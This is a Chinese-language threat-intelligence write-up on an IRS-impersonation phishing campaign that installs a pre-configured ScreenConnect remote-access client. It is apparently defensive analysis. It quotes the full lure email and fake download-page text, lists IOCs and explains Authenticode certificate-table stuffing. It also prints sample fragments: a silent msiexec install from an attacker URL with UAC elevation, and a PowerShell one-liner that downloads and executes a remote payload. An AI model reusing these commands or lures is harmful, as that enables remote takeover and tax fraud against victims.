# [事件] 报税季假冒 IRS 税务文档预览页诱导点击下载运行预配置 ScreenConnect 远控

* **攻击类型**：高危权限诱导 · 假冒美国国税局（IRS）税务通知邮件与仿真文档预览落地页，诱导下载并运行携带有效数字签名、经 Microsoft Authenticode 证书表填充（Authenticode Stuffing）预配置恶意中继的 `ConnectWise ScreenConnect` 远控客户端
* **活跃时间与地区**：2025 年 4 月 – 7 月（截至 2025-07-14 报告发布时已持续活跃约 3 个月；关联武器化 RMM 样本延伸至 2025-11 至 2026-12） · 美国（零售客户、企业财务与个人纳税人；关联实样亦涉及医疗招投标等行业） · **披露定量指标**：CyberProof 追踪确认该 IRS 主题钓鱼活动已连续运行约 **3 个月**，且涉案样本签名证书在报告撰写时仍处于**未吊销（Active）**状态。
* **涉事软件与样本**：
  * **滥用商业远控软件**：`ConnectWise ScreenConnect`（交付文件名 `ScreenConnect.ClientSetup.exe` / 伪装文件名 `IRS-Statement.pdf` 背后实际落盘安装包）
  * **仿冒身份与钓鱼投递链**：仿冒美国国税局（IRS）；钓鱼发件邮箱 `eloosli@precisegrind.com`；仿冒官网文档预览域名 `doc-irs.us`（路径 `doc-irs.us/secure/`）
  * **恶意中继与网络 IOC**：`.top` 顶级域名中继服务器（参数含 `e=Access&s=Guest&grp=0&f`）、`limpilimpieza[.]net/z`、IP `141.11.164.2`
  * **报告披露样本 MD5 哈希**：`11541d1b1d5b6af6acaf2ae2c4b713ad`、`c9a52422f5883cf813e1863122223a15`
  * **关联本地实测落盘样本（3 份商业 RMM 武器化实样）**：
    1. **ScreenConnect 构建模板泄露批处理实样（`ZoomWorkspace.ClientSetup.bat`）**：2025-11-19 捕获，1,787 字节，含开发者模板注释与 `SC_MSI_URL=hxxps://eazmilez[.]top/Bin/ScreenConnect[.]ClientSetup[.]msi?e=Access&y=Guest`；SHA-256 `0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e`（样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba_0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e.zip`、`payloads/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba230c.bat`）
    2. **ConnectWise 医疗招标诱饵 LNK 实样（`RFP_Invitation_MGH-2026-1047 .lnk`）**：2026-11-04 捕获，2,655 字节，无窗调用 PowerShell `-EncodedCommand`（解码拉取 `hxxps://im-quirky[.]com/csr/payload[.]ps1`）；SHA-256 `d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365`（样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ConnectWise-HealthcareRFP-LNK_d08569427291_d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip`、`payloads/ConnectWise-HealthcareRFP-LNK_d08569427291a4ec.lnk`）
    3. **合法 DigiCert 签名 ConnectWise ScreenConnect MSI 实样**：2026-12-04 捕获，10,260,480 字节，携带完整 `DigiCert Trusted G4 Code Signing RSA4096 SHA384 2021 CA10` / `DigiCert Trusted Root G4` 签名链；SHA-256 `4c5ee2ea8c44943818b95f71dd0ec8197c1f5a4e372d5a8a7ea6d7f74b9f41d9`（样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ScreenConnect-RMM-Abuse_4c5ee2ea8c44_4c5ee2ea8c44943818b95f71dd0ec8197c1f5a4e372d5a8a7ea6d7f74b9f41d9.zip`、`payloads/ScreenConnect-RMM-Abuse_4c5ee2ea8c449438.msi`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假冒 IRS 重要税务通知邮件施压与引导点击

* **行为序列与强迫交互**：
  1. 攻击者使用 `eloosli@precisegrind.com` 等邮箱向受害者（包含零售客户）投递冒充美国国税局（IRS）的钓鱼邮件，主题与正文声称税务账户存在重要更新，要求立即审阅附件通知。
  2. 邮件列出三项紧迫建议操作，并以“未及时回应将招致 IRS 进一步行动”施压，引导受害者点击正文显眼的蓝色按钮 **`"View Your Notice"`**。
* **真实诱骗原话 / 界面文案**：

> **【假冒 IRS 税务通知钓鱼邮件全文原话（报告实景截图提取）】**
> * `"Important Tax Notice from the Internal Revenue Service (IRS)"`（“来自美国国税局（IRS）的重要税务通知”）
> * `"Dear Taxpayer,"`（“尊敬的纳税人：”）
> * `"This notice is to inform you of an important update regarding your tax account. Please find your official notice attached to this email for immediate review."`（“本通知旨在告知您税务账户有一项重要更新。请查阅随附的官方通知并立即审阅。”）
> * `"Suggested Actions:"`（“建议操作：”）
>   * `"View your notice: Open the attached document to review the details of this notice."`（“查看您的通知：打开附件文档以审阅本通知详情。”）
>   * `"Respond promptly: Follow the instructions provided in the attached notice to address the issue."`（“及时回应：按照随附通知中的指引处理该问题。”）
>   * `"Contact a tax professional: If you require assistance, consult with a qualified tax advisor."`（“联系税务专业人士：如需协助，请咨询具备资质的税务顾问。”）
> * `"Failure to respond may result in further action by the IRS."`（“未能及时回应可能会导致 IRS 采取进一步行动。”）
> * 按钮文本：`"View Your Notice"`（“查看您的通知”）
> * 底部免责声明：`"This is an automated notification from the IRS. Do not reply to this email."` / `"© 2025 Internal Revenue Service. All rights reserved."`（“此为 IRS 自动通知，请勿回复此邮件。”）

![阶段 1 实景（报告原图）：假冒 IRS 重要税务通知钓鱼邮件截图，以“Failure to respond may result in further action by the IRS.”施压并诱导点击蓝色“View Your Notice”链接](../../assets/report_screenshots/p1_perm/www-cyberproof-com-e611bba967_0fa4ae2f.png)

#### 阶段 2：高仿 IRS 安全文档预览页诱骗下载 `ScreenConnect` 安装器

* **行为序列与强迫交互**：
  1. 点击邮件中的 `"View Your Notice"` 后，浏览器跳转至攻击者搭建的仿真政府门户 `doc-irs.us/secure/`（标签页标题为 `IRS Document`）。
  2. 页面顶部复刻美国政府官网横幅（含美国国旗图标与 IRS 徽标），中央展示写有 **`"IRS-Statement.pdf / 2.4MB / Ready"`** 的伪造 PDF 文件卡片与醒目的蓝色 **`"DOWNLOAD DOCUMENTS"`** 按钮，宣称“为避免税务记录出现问题，必须通过安全方式访问并下载您的 IRS 文档”。
  3. 当受害者点击 `IRS-Statement.pdf` 或 `"DOWNLOAD DOCUMENTS"` 后，页面实际向终端下发的是伪装客户端 **`ScreenConnect.ClientSetup.exe`**（而非 PDF 文档）。
* **真实诱骗原话 / 界面文案**：

> **【`doc-irs.us/secure/` 假冒 IRS 税务文档预览页原话（报告实景截图提取）】**
> * 顶部政府横幅：`"An official website of the United States Government Here's how you know"`（“美国政府官方网站 鉴别方式”）
> * 主标题：`"Review Your Tax Information"`（“审阅您的税务信息”）
> * 诱导说明：`"To prevent any issues with your tax records, it's essential to access and download your IRS documents securely"`（“为避免您的税务记录出现任何问题，请务必安全地访问并下载您的 IRS 文档”）
> * 文件卡片：`"IRS-Statement.pdf"` / `"2.4MB"` / `"Ready"`（“IRS 税务声明.pdf / 2.4MB / 已就绪”）
> * 下载按钮：`"DOWNLOAD DOCUMENTS"`（“下载文档”）

![阶段 2 实景（报告原图）：doc-irs.us/secure/ 高仿 IRS 税务文档预览页面，展示伪造“IRS-Statement.pdf (2.4MB Ready)”文件卡片与“DOWNLOAD DOCUMENTS”按钮，右侧下载记录暴露实际落盘文件为 ScreenConnect.ClientSetup.exe](../../assets/report_screenshots/p1_perm/www-cyberproof-com-e611bba967_5654ba55.png)

#### 阶段 3：利用有效数字签名绕过信任校验并运行预配置客户端

* **行为序列与强迫交互**：
  1. 受害者运行下载的 `ScreenConnect.ClientSetup.exe`（或同类关联武器化批次中的 DigiCert 签名 MSI / `ZoomWorkspace.ClientSetup.bat` 触发 `RunAs` UAC 提权并静默执行 `msiexec /i ... /qn /norestart`）。
  2. 与早期使用已吊销证书的恶意投放器不同，本波 IRS 样本携带**处于有效期内（未吊销）的数字签名**，同时通过 **Microsoft Authenticode 证书表填充（Authenticode Stuffing）** 将攻击者自定义参数直接写入 PE 文件的证书表附加区——包括远端连接服务器地址、客户端弹窗显示文案及伪造品牌 Logo，且整个数字签名校验依然保持完全有效，从而绕过终端安全软件与用户对未签名程序的戒备。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Authenticode 填充自定义弹窗与文档查看器伪装）】**
> * 攻击者利用 Microsoft Authenticode 证书表填充技术，在不破坏官方数字签名完整性的前提下将定制的对话框提示文本与品牌 Logo 嵌入安装程序，使受害者将其误认为查看加密税单或正常协作所需的合法可信组件并确认运行。

#### 阶段 4：静默回连 `.top` 域名中继服务器并授予完整桌面远控

* **行为序列与强迫交互**：
  1. 预配置的 `ConnectWise ScreenConnect` 客户端安装启动后，自动读取证书表填充区中的配置参数，向攻击者控制的 `.top` 顶级域名中继服务器发起连接（命令行参数形如 `e=Access&s=Guest&grp=0&f...`）。
  2. 一旦客户端上线注册至攻击者租户会话（`Access` / `Guest`），攻击者即在不落地传统病毒木马的前提下获得目标主机的完整远程桌面交互控制、屏幕查看、文件传输与系统级命令执行权限，进而窃取财务数据与企业内网访问权。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段客户端上线后向受害者展示的额外文字话术。

---

### 真实样本静态逆向与代码对抗特征

* **Microsoft Authenticode 证书表填充（Authenticode Stuffing）机制（CyberProof 2025-07）**：
  * Windows PE Authenticode 签名校验会跳过 `WIN_CERTIFICATE` 结构体末尾特定的未校验填充/属性区域，导致任何在合法签名二进制文件基础上额外写入配置数据的操作不会使签名失效。
  * ConnectWise ScreenConnect 原生支持从安装器证书表附加区域读取预设配置（含远端中继服务器 URL、对话框文案、定制图标等），使得攻击者能够以**有效且未吊销的商业签名**批量定制面向不同钓鱼主题（如 IRS 报税、`.top` 中继域、`e=Access&s=Guest&grp=0` 会话参数）的木马化正版 RMM 客户端。
* **关联本地武器化 RMM 实样静态取证特征**：
  * **构建模板泄露批处理（`ZoomWorkspace.ClientSetup.bat`，SHA-256 `0e4f30b737ba...`）**：
    * 1,787 字节纯文本批处理脚本（`printable_ratio = 1.0`），内部原样保留地下构建模板注释与静默部署命令：
      ```bat
      :: ====== EDIT THIS: paste the MSI URL you built in ScreenConnect/Control ======
      set "SC_MSI_URL=hxxps://eazmilez[.]top/Bin/ScreenConnect[.]ClientSetup[.]msi?e=Access&y=Guest"
      ```
    * 通过 `Start-Process '%~f0' -Verb RunAs` 诱导触发 UAC 自提权，随后以 `msiexec.exe /i ... /qn /norestart` 静默安装预配置 `ScreenConnect` MSI。
  * **医疗招标 LNK 无文件加载器（`RFP_Invitation_MGH-2026-1047 .lnk`，SHA-256 `d08569427291...`）**：
    * 2,655 字节标准 ShellLink 快捷方式（头魔数 `4c00000001140200...`），目标指向 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`，传入 `-w hidden -ep bypass -EncodedCommand ...`（UTF-16LE Base64 解码后为 `iex(New-Object Net.WebClient).DownloadString('hxxps://im-quirky[.]com/csr/payload[.]ps1')`），无文件拉取部署 ConnectWise RMM 代理。
  * **DigiCert 签名 ConnectWise ScreenConnect MSI 实样（SHA-256 `4c5ee2ea8c44...`）**：
    * `10,260,480` 字节 OLE/MSI 容器（头魔数 `d0cf11e0a1b11ae1`），携带完整 `DigiCert Trusted G4 Code Signing RSA4096 SHA384 2021 CA10` 与 `DigiCert Trusted Root G4` 代码签名证书链，二进制特征包含 `ScreenConnect Software`、`ocsp[.]digicert[.]com`、`crl3[.]digicert[.]com`、`crl4[.]digicert[.]com` 及托管自定义动作封装 `SfxCA[.]dll` / `zzzzInvokeManagedCustomActionOutOfProcW`，印证商业正版签名 RMM 安装包被直接用于恶意投递的静态零特征对抗边界。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [CyberProof: ConnectWise ScreenConnect IRS-Themed Phishing Attacks](https://www.cyberproof.com/blog/connectwise-screenconnect-attacks-part-2-irs-themed-attacks)
* **真实下载样本**：
  * **ConnectWise ScreenConnect 泄露构建模板批处理实样（`ZoomWorkspace.ClientSetup.bat`，2025-11-19）**
    * [MalwareBazaar / 本地实样 SHA-256：`0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e`](https://bazaar.abuse.ch/sample/0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e/)
    * 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba_0e4f30b737ba230c6f2068edc47e7da75f8814fd63e8674f150b1bf1ff70984e.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ScreenConnect-ZoomTemplate-BAT_0e4f30b737ba230c.bat`
  * **ConnectWise 医疗招标诱饵 LNK 实样（`RFP_Invitation_MGH-2026-1047 .lnk`，2026-11-04）**
    * [MalwareBazaar / 本地实样 SHA-256：`d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365`](https://bazaar.abuse.ch/sample/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365/)
    * 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ConnectWise-HealthcareRFP-LNK_d08569427291_d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ConnectWise-HealthcareRFP-LNK_d08569427291a4ec.lnk`
  * **合法 DigiCert 签名 ConnectWise ScreenConnect MSI 实样（2026-12-04）**
    * [MalwareBazaar / 本地实样 SHA-256：`4c5ee2ea8c44943818b95f71dd0ec8197c1f5a4e372d5a8a7ea6d7f74b9f41d9`](https://bazaar.abuse.ch/sample/4c5ee2ea8c44943818b95f71dd0ec8197c1f5a4e372d5a8a7ea6d7f74b9f41d9/)
    * 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ScreenConnect-RMM-Abuse_4c5ee2ea8c44_4c5ee2ea8c44943818b95f71dd0ec8197c1f5a4e372d5a8a7ea6d7f74b9f41d9.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ScreenConnect-RMM-Abuse_4c5ee2ea8c449438.msi`
